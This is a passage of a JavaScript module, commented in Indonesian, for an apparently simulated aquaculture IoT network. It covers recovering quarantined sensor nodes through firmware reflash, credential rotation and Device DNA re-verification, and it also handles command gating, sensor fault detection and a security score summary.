      mulaiT: s.mulaiT, jahatMulaiT: s.jahatMulaiT, selesaiT: s.selesaiT,
      pesan: `Simulasi "${meta.label}" berjalan ±${fmt(meta.durasiDtk)} dtk simulasi (sasaran: ${sasaran}).`,
    };
  }

  /** Hentikan simulasi serangan (semua bila id kosong). */
  hentikanSerangan(id = null) {
    const t = this.ctx.waktu();
    for (const s of [...this.serangan]) if (!id || s.id === id || s.jenis === id) this._selesaiSerangan(s, t);
  }

  // =========================================================
  // Pemulihan, kebijakan, kueri
  // =========================================================
  /**
   * Pulihkan node terisolasi: tolak bila serangan masih aktif; remediasi firmware, rotasi kredensial,
   * verifikasi ulang Device DNA → TERVERIFIKASI, ACL dipulihkan, insiden DIPULIHKAN, peristiwa PULIH_NODE.
   * @returns {{ok:boolean, alasan:string, kecocokan?:number, langkah?:string[]}}
   */
  pulihkan(perangkatId) {
    const t = this.ctx.waktu();
    const p = this._cari(perangkatId);
    if (!p) return { ok: false, alasan: 'Perangkat tidak ditemukan' };
    const st = this._st.get(p.id);
    if (p.jenis === 'asing') {
      return { ok: false, alasan: 'Perangkat asing tidak dipulihkan — MAC & sidik jaringannya tetap di daftar hitam. Daftarkan lewat admin bila memang sah.' };
    }
    if (p.status !== 'TERISOLASI' || !st) return { ok: false, alasan: `${p.nama} tidak sedang terisolasi (status ${p.status})` };
    const aktif = this.serangan.find((s) => s.targetId === p.id);
    if (aktif) {
      return { ok: false, alasan: `Ditolak: serangan "${aktif.label}" masih aktif pada ${p.nama} (fase: ${aktif.fase}). Tunggu hingga aktivitas berbahaya berhenti.` };
    }
    if (t - st.buktiNonFwT < 2 * JENDELA) {
      return { ok: false, alasan: `Ditolak: aktivitas mencurigakan masih terdeteksi ${fmt(t - st.buktiNonFwT)} dtk lalu pada ${p.nama}.` };
    }
    const langkah = [];
    let diflashUlang = false;
    if (st.fwTeramati !== st.ref.fwHash) {
      // Remediasi: firmware resmi bertanda tangan ditanam ulang → node reboot dengan sesi baru
      st.fwTeramati = st.ref.fwHash;
      p.firmware.hash = st.ref.fwHash;
      p.firmware.cocok = true;
      st.dev = 0.2;
      st.tPub = null;
      st.intervalAktual = null;
      st.sambungUlang = true;
      st.geser.length = 0;
      diflashUlang = true;
      langkah.push(`Firmware resmi ${st.ref.fwHash} ditanam ulang via OTA bertanda tangan gateway`);
    }
    langkah.push(`Kredensial MQTT & sertifikat klien "${p.mqttClientId}" dirotasi`);
    // Verifikasi ulang: identitas (MAC, firmware, sidik jaringan) + perilaku 30 dtk terakhir
    const w = diflashUlang ? jendelaKosong() : (st.wTerakhir || jendelaKosong());
    const adaPerilaku = !diflashUlang && st.geser.length >= PANJANG_GESER;
    const x = adaPerilaku ? this._hitungFitur(p, st) : null;
    const dna = this._hitungDna(p, st, w, x);
    const skor = this.model && adaPerilaku ? aman(skorIsolationForest(this.model, x)) : 0;
    if (dna.mentah < 0.85) {
      return { ok: false, alasan: `Verifikasi Device DNA gagal (${fmt(dna.mentah * 100)}% < 85%) — periksa node secara fisik.`, kecocokan: r3(dna.mentah), langkah };
    }
    if (skor >= this.opsi.ambangAnomali) {
      return { ok: false, alasan: `Skor anomali 30 dtk terakhir masih ${fmt(skor, 2)} (≥ ambang ${fmt(this.opsi.ambangAnomali, 2)}) — coba lagi sebentar.`, kecocokan: r3(dna.mentah), langkah };
    }
    langkah.push(`Device DNA terverifikasi ulang (${fmt(dna.mentah * 100)}%)`);
    p.status = 'TERVERIFIKASI';
    p.vlan = VLAN.produksi;
    p.aclAktif = true;
    p.karantina = null;
    p.alasan = [];
    p.skorAnomali = r3(skor);
    st.debounce = 0;
    st.bersih = 0;
    st.kecocokanEwma = dna.mentah;
    st.skorEwma = Math.min(st.skorEwma, 0.45);
    p.dna.kecocokan = r3(dna.mentah);
    p.dna.komponen = dna.komponen;
    this._perbaruiSidikTeramati(p, st);
    for (const ins of this.insiden) {
      if (ins.perangkatId !== p.id || ins.status === 'DIPULIHKAN') continue;
      ins.status = 'DIPULIHKAN';
      ins.tPulih = t;
      this._insidenAktif.delete(ins.id);
      ins.langkah.push({ kode: 'VERIFIKASI_DNA', label: LABEL_LANGKAH.VERIFIKASI_DNA, t, offsetMs: 0, detail: langkah.join('; ') });
      ins.langkah.push({ kode: 'ACL_DIPULIHKAN', label: LABEL_LANGKAH.ACL_DIPULIHKAN, t, offsetMs: this._ms(120, 220),
        detail: `Izin pub/sub "${p.mqttClientId}" dipulihkan; ${p.mac} kembali ke VLAN ${VLAN.produksi}` });
      ins.langkah.push({ kode: 'DIPULIHKAN', label: LABEL_LANGKAH.DIPULIHKAN, t, offsetMs: this._ms(300, 500), detail: 'Node kembali TERVERIFIKASI' });
    }
    p.insidenId = null;
    st.insidenId = null;
    this.ctx.mqtt('tambak/keamanan/acl', 'gateway→broker', { aksi: 'PULIHKAN', clientId: p.mqttClientId, vlan: VLAN.produksi }, true);
    this.ctx.peristiwa('PULIH_NODE', { perangkatId: p.id, kolamId: p.kolamId ?? null });
    this.ctx.notif({
      kategori: 'keamanan', level: 'aman', judul: `${p.nama} dipulihkan & terverifikasi`,
      isi: `${langkah.join(' · ')}. ACL dipulihkan, kembali ke VLAN ${VLAN.produksi}.`,
      sumber: p.id, kolamId: p.kolamId ?? null, kunci: `keamanan:pulih:${p.id}`, aksi: { id: 'keamanan', label: 'Buka Keamanan Siber' },
    });
    this.ctx.log('aman', `${p.nama} dipulihkan: ${langkah.join('; ')}.`, 'keamanan');
    return { ok: true, alasan: '', kecocokan: r3(dna.mentah), langkah };
  }

  aturAmbang(nilai) {
    const v = Number(nilai);
    if (!Number.isFinite(v)) return this.opsi.ambangAnomali;
    this.opsi.ambangAnomali = r2(batas(v, 0.5, 0.95));
    this.ctx.log('info', `Ambang skor anomali diatur ke ${fmt(this.opsi.ambangAnomali, 2)}.`, 'keamanan');
    return this.opsi.ambangAnomali;
  }

  aturIsolasiOtomatis(aktif) {
    this.opsi.isolasiOtomatis = Boolean(aktif);
    this.ctx.log(aktif ? 'info' : 'peringatan', `Isolasi otomatis ${aktif ? 'AKTIF' : 'NONAKTIF — insiden hanya dipantau'}.`, 'keamanan');
    return this.opsi.isolasiOtomatis;
  }

  /** @param {string|number} perangkatIdAtauKolamId id perangkat atau nomor kolam */
  terisolasi(perangkatIdAtauKolamId) {
    const p = this._cari(perangkatIdAtauKolamId);
    return p ? p.status === 'TERISOLASI' : false;
  }

  /**
   * Apakah perintah dari `sumber` ('fisik'|'dashboard'|'cloud') ke kolam boleh lewat jaringan?
   * Engine tetap menilai kualitas air untuk jalur fisik (kanal karantina terverifikasi).
   * @returns {{ok:boolean, alasan:string, kanal:'normal'|'karantina'|'diblokir'}}
   */
  izinkanPerintah(sumber, kolamId) {
    const p = this._cari(kolamId);
    if (!p || p.status !== 'TERISOLASI') return { ok: true, alasan: '', kanal: 'normal' };
    if (sumber === 'fisik') {
      return { ok: true, alasan: `Kanal karantina terverifikasi: tombol fisik gateway → STM32 → ${p.id} (VLAN ${VLAN.karantina})`, kanal: 'karantina' };
    }
    return {
      ok: false, kanal: 'diblokir',
      alasan: `Node ${p.id} dalam karantina VLAN ${VLAN.karantina}${p.insidenId ? ` (${p.insidenId})` : ''} — perintah ${sumber} lewat jaringan ditolak; gunakan kontrol fisik terverifikasi di gateway`,
    };
  }

  // =========================================================
  // Fault detection (FR-12)
  // =========================================================
  _kunciFault(perangkatId, sensor, jenis) { return `fault:${perangkatId}:${sensor}:${jenis}`; }

  _lwt(p, online, t) {
    const kunci = this._kunciFault(p.id, 'node', 'LWT_PUTUS');
    if (!online) this._aktifkanFault({ perangkatId: p.id, kolamId: p.kolamId ?? null, ip: p.ip, t, sensor: 'node', jenis: 'LWT_PUTUS', nilai: null });
    else this._pulihkanFault(kunci, t, true);
  }

  /**
   * Fault detection sensor — dipanggil engine tiap evaluasi AI (30 dtk) per kolam.
   * @returns {object[]} daftar fault AKTIF untuk kolam tsb.
   */
  periksaSensor(kolam, t = this.ctx.waktu()) {
    if (!kolam || kolam.id == null) return [];
    const pid = `esp32-kolam${kolam.id}`;
    const p = this._peta.get(pid);
    const dasar = { perangkatId: pid, kolamId: kolam.id, ip: p ? p.ip : null, t };
    if (kolam.online === false) {
      this._aktifkanFault({ ...dasar, sensor: 'node', jenis: 'LWT_PUTUS', nilai: null });
      return this._faultKolam(kolam.id);
    }
    this._pulihkanFault(this._kunciFault(pid, 'node', 'LWT_PUTUS'), t, true);
    const u = kolam.ukur || {};
    const kedalamanCm = aman(Number(kolam.geom && kolam.geom.kedalamanM) * 100, 90);
    let phBermasalah = false;
    for (const sensor of SENSOR_DIPERIKSA) {
      const v = sensor === 'level' ? u.levelCm : u[sensor];
      const kosong = v === null || v === undefined || typeof v !== 'number' || Number.isNaN(v);
      if (sensor === 'do') {
        if (!kosong) this._doPernah.add(kolam.id);
        const terpasang = typeof this.opsi.adaDo === 'boolean' ? this.opsi.adaDo : this._doPernah.has(kolam.id);
        if (!terpasang) continue; // Sensor DO belum dipasang (pra-hibah) → null bukan kerusakan
      }
      const kNull = this._kunciFault(pid, sensor, 'NULL');
      const kEks = this._kunciFault(pid, sensor, 'EKSTREM');
      if (kosong) {
        this._aktifkanFault({ ...dasar, sensor, jenis: 'NULL', nilai: null });
        if (sensor === 'ph') phBermasalah = true;
        continue;
      }
      this._pulihkanFault(kNull, t, false);
      const [lo, hi] = sensor === 'level' ? [0, kedalamanCm + 20] : INFO_SENSOR[sensor].rentang;
      if (!Number.isFinite(v) || v < lo || v > hi) {
        this._aktifkanFault({ ...dasar, sensor, jenis: 'EKSTREM', nilai: Number.isFinite(v) ? r2(v) : null, rentang: [lo, hi] });
        if (sensor === 'ph') phBermasalah = true;
      } else {
        this._pulihkanFault(kEks, t, false);
      }
    }
    const kDatar = this._kunciFault(pid, 'ph', 'DATAR');
    const d = phBermasalah ? null : this._analisisDatarPh(kolam, t);
    if (d && d.datar) this._aktifkanFault({ ...dasar, sensor: 'ph', jenis: 'DATAR', nilai: r4(d.std), rentangNilai: r4(d.rentang) });
    else if (d && d.std15 >= 0.005) this._pulihkanFault(kDatar, t, false);
    return this._faultKolam(kolam.id);
  }

  /** Simpangan baku pH 60 menit terakhir dari kolam.riwayat (butuh ≥ 50 titik mencakup ≥ 58 menit). */
  _analisisDatarPh(kolam, t) {
    const r = kolam.riwayat;
    if (!Array.isArray(r) || r.length < 50) return null;
    const tBatas = t - 3600;
    const nilai = [];
    let tAwal = Infinity;
    let tAkhir = -Infinity;
    for (let i = r.length - 1; i >= 0; i--) {
      const e = r[i];
      if (!e) continue;
      if (e.t < tBatas) break;
      if (typeof e.ph === 'number' && Number.isFinite(e.ph)) {
        nilai.push(e.ph);
        if (e.t < tAwal) tAwal = e.t;
        if (e.t > tAkhir) tAkhir = e.t;
      }
    }
    if (nilai.length < 50 || tAkhir - tAwal < 3480) return null;
    let lo = Infinity;
    let hi = -Infinity;
    for (const v of nilai) { if (v < lo) lo = v; if (v > hi) hi = v; }
    const std = simpangan(nilai);
    return { datar: std < 0.005, std, rentang: hi - lo, std15: simpangan(nilai.slice(0, 15)) };
  }

  _faultKolam(kolamId) {
    const hasil = [];
    for (const f of this._faultMap.values()) if (f.kolamId === kolamId) hasil.push(f);
    return hasil;
  }

  _aktifkanFault(info) {
    const kunci = this._kunciFault(info.perangkatId, info.sensor, info.jenis);
    this._faultBersih.delete(kunci);
    const ada = this._faultMap.get(kunci);
    if (ada) {
      ada.tTerakhir = info.t;
      if (info.nilai !== undefined) ada.nilai = info.nilai;
      return ada;
    }
    const meta = INFO_SENSOR[info.sensor];
    const f = {
      id: `FLT-${pad(++this._n.fault, 4)}`, kunci, t: info.t, tTerakhir: info.t, perangkatId: info.perangkatId,
      kolamId: info.kolamId ?? null, sensor: info.sensor, labelSensor: meta.label, jenis: info.jenis,
      nilai: info.nilai ?? null, satuan: meta.satuan, rentang: info.rentang || null, status: 'AKTIF',
      saran: SARAN_FAULT[info.sensor][info.jenis] || 'Periksa perangkat di lapangan.', tPulih: null, durasiDtk: 0,
    };
    this.fault.unshift(f);
    this._faultMap.set(kunci, f);
    if (this.fault.length > MAKS.fault) {
      const idx = this.fault.map((x) => x.status).lastIndexOf('PULIH');
      if (idx >= 0) this.fault.splice(idx, 1);
    }
    const tempat = f.kolamId != null ? `Kolam ${f.kolamId}` : 'Unit Limbah';
    const satuan = meta.satuan ? ` ${meta.satuan}` : '';
    let nilaiTeks;
    if (f.jenis === 'NULL') nilaiTeks = 'mengirim nilai null';
    else if (f.jenis === 'EKSTREM') nilaiTeks = `terbaca ${f.nilai == null ? 'tak hingga' : fmt(f.nilai, 2)}${satuan} (rentang fisik ${fmt(f.rentang[0])}–${fmt(f.rentang[1])}${satuan})`;
    else if (f.jenis === 'DATAR') nilaiTeks = `simpangan baku ${fmt(f.nilai, 4)} < 0,005 selama ≥ 60 menit`;
    else nilaiTeks = 'Last Will diterima broker';
    const judul = f.jenis === 'LWT_PUTUS'
      ? `Node ${tempat} terputus (MQTT LWT)`
      : `Sensor ${meta.pendek} ${tempat}: ${LABEL_JENIS_FAULT[f.jenis]}`;
    this.ctx.notif({
      kategori: 'perangkat', level: f.jenis === 'LWT_PUTUS' ? 'kritis' : 'peringatan', judul,
      isi: `${f.perangkatId}${info.ip ? ` (${info.ip})` : ''} · ${meta.label} ${nilaiTeks}. Saran: ${f.saran}`,
      sumber: f.perangkatId, kolamId: f.kolamId, kunci,
      aksi: f.jenis === 'DATAR' ? { id: 'kalibrasi', label: 'Buka Guided Calibration' } : { id: 'keamanan', label: 'Lihat Fault Detection' },
    });
    this.ctx.mqtt('tambak/perangkat/fault', 'gateway→dashboard', { id: f.id, kolam: f.kolamId, perangkat: f.perangkatId, sensor: f.sensor, jenis: f.jenis, nilai: f.nilai }, false);
    this.ctx.log('peringatan', `${f.id} ${judul} — ${f.saran}`, 'fault');
    return f;
  }

  _pulihkanFault(kunci, t, segera) {
    const f = this._faultMap.get(kunci);
    if (!f) return;
    const n = (this._faultBersih.get(kunci) || 0) + 1;
    if (!segera && n < 2) { this._faultBersih.set(kunci, n); return; } // butuh 2 evaluasi bersih (anti-kedip)
    this._faultBersih.delete(kunci);
    this._faultMap.delete(kunci);
    f.status = 'PULIH';
    f.tPulih = t;
    f.durasiDtk = Math.max(0, t - f.t);
    const tempat = f.kolamId != null ? `Kolam ${f.kolamId}` : 'Unit Limbah';
    const meta = INFO_SENSOR[f.sensor];
    const judul = f.jenis === 'LWT_PUTUS' ? `Node ${tempat} kembali online` : `Sensor ${meta.pendek} ${tempat} pulih`;
    this.ctx.notif({
      kategori: 'perangkat', level: 'aman', judul,
      isi: `${f.id} (${LABEL_JENIS_FAULT[f.jenis]}) teratasi setelah ${fmt(f.durasiDtk / 60, 1)} menit.`,
      sumber: f.perangkatId, kolamId: f.kolamId, kunci: `${kunci}:pulih`, aksi: { id: 'keamanan', label: 'Lihat Fault Detection' },
    });
    this.ctx.log('aman', `${f.id} pulih: ${judul}.`, 'fault');
  }

  // =========================================================
  // Ringkasan (dipakai engine KPI, header, layar gateway, tampilan Keamanan)
  // =========================================================
  get ringkasan() {
    let total = 0, sah = 0, asing = 0, terverifikasi = 0, terisolasi = 0, diblokir = 0, mencurigakan = 0, baru = 0, offline = 0;
    let terpetakan = 0;
    let asingAktif = 0;
    for (const p of this.perangkat) {
      if (p.jenis === 'decoy') continue;
      total++;
      if (p.jenis === 'asing') { asing++; if (p.online && p.status !== 'DIBLOKIR') asingAktif++; }
      else { sah++; if (p.dna && p.dna.sidik) terpetakan++; }
      if (p.status === 'TERVERIFIKASI') terverifikasi++;
      else if (p.status === 'TERISOLASI') terisolasi++;
      else if (p.status === 'DIBLOKIR') diblokir++;
      else if (p.status === 'MENCURIGAKAN') mencurigakan++;
      else if (p.status === 'BARU') baru++;
      else if (p.status === 'OFFLINE') offline++;
    }
    const insidenAktif = this._insidenAktif.size;
    const faultAktif = this._faultMap.size;
    const skor = 100 - 20 * terisolasi - 12 * insidenAktif - 6 * mencurigakan - Math.min(15, 3 * faultAktif) - 5 * asingAktif;
    const m = this.infoModel || {};
    return {
      totalPerangkat: total, // tanpa decoy (termasuk perangkat asing yang tercatat)
      perangkatSah: sah,
      perangkatAsing: asing,
      terverifikasi, terisolasi, diblokir, mencurigakan, baru, offline,
      eksposurPublik: 0, // semua node di LAN privat 192.168.50.0/24 di belakang NAT/firewall gateway
      portTerbukaPublik: 0,
      insidenAktif,
      insidenTotal: this._n.insiden,
      faultAktif,
      faultTotal: this._n.fault,
      seranganAktif: this.serangan.length,
      decoySentuhan: this.decoy.totalSentuhan,
      decoyTangkapan: this._n.tangkapan,
      skorKeamanan: Math.round(batas(aman(skor, 100), 0, 100)),
      cakupanDna: sah ? Math.round((100 * terpetakan) / sah) : 100,
      ppsTotal: this.lalulintas.ppsTotal,
      mbpsLan: this.lalulintas.mbpsLan,
      paketDiblokir: this.lalulintas.paketDiblokir,
      isolasiOtomatis: this.opsi.isolasiOtomatis,
      modelAnomali: {
        nama: m.nama || 'Isolation Forest', nPohon: m.nPohon || 0, ukuranSampel: m.ukuranSampel || 0,
        ambang: this.opsi.ambangAnomali, ambangDisarankan: m.ambangDisarankan ?? JARINGAN.AMBANG_ANOMALI,
        metrik: m.metrik || null, aktif: Boolean(this.model),
      },
    };
  }
}
